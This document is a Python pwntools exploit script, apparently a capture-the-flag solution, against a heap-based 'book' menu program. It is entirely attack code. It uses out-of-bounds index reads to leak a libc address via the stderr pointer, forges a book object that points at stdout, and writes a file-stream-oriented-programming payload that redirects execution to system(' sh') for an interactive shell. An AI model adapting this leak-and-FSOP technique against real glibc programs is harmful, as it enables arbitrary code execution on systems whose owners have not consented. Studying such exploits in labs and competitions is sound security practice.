#!/usr/bin/env python3

from pwn import *

PATH = "./main"
LIBC_PATH = "libc.so.6"
LD_PATH = "ld-2.35.so"

exe = context.binary = ELF(PATH, checksec=False)
libc = ELF(LIBC_PATH, checksec=False)
ldd = ELF(LD_PATH, checksec=False)

def start_book(p, title: bytes, num_pages: int):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b"Enter your book's title: ", title)
    p.sendlineafter(b"Enter your book's page count: ", str(num_pages).encode())
    p.recvuntil(b'Book created!\n')

def write_book(p, book_idx: int, page_contents: list):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'Enter book index: ', str(book_idx).encode())
    for i, content in enumerate(page_contents):
        p.sendlineafter(f"Page {i+1}: ".encode(), content)
    # Returns to menu automatically after all pages

def read_book(p, book_idx: int):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'Enter book index: ', str(book_idx).encode())

def delete_book(p, book_idx: int):
    p.sendlineafter(b'> ', b'4')
    p.sendlineafter(b'Enter book index: ', str(book_idx).encode())
    # Book is freed, returns to menu automatically

def exit_program(p):
    p.sendlineafter(b'> ', b'5')





books_addr = 0x4040C0


p = process(PATH,aslr=False)

start_book(p,"1",-1)
start_book(p,"1",-1)
start_book(p,"1",-1)
start_book(p,"1",-1)
start_book(p,"1",-1)


# 0x3fe5a8 -> 0x4040a0 -> stderr@GLIBC_2.2.5  
ptr_stderr = 0x3fe5a8
read_book(p,(ptr_stderr - books_addr) // 8)
libc_leak = u64(p.recvline().strip().ljust(8,p8(0)))
print("libc_leak",hex(libc_leak))
libc.address = libc_leak- 0x21a6a0
print("libc.address",hex(libc.address))


# create a fake book object into stdout
write_book(p,(ptr_stderr - books_addr) // 8,[
    b"A" * 32 + p64(1) + p64(libc.sym["_IO_2_1_stdout_"]) + b"\n"
])





# gdb.attach(p,"""
# source gg.py
# b *0x0155555280EEF            
# b *_IO_vtable_check
# """)


lock = libc.address + 0x21a970
print("lock",hex(lock))

# arb write into stdout, time to fsop
payload = flat({
    0: b" sh\0",
    8: p64(0),
    32: p64(0),
    136: lock,
    160: libc.sym["_IO_2_1_stdout_"] - 16,
    192: p64(-1,sign="signed"),
    200: libc.sym["system"],
    208: libc.sym["_IO_2_1_stdout_"] + 0x60,
    216: p64(libc.address + 0x215f58 - 0x38)
},filler=p8(0)) 


# print(hex(libc.sym["__GI__IO_wfile_overflow"]))

write_book(p,1,[payload + b"\n"])


p.interactive()




# attack both stdout and stderr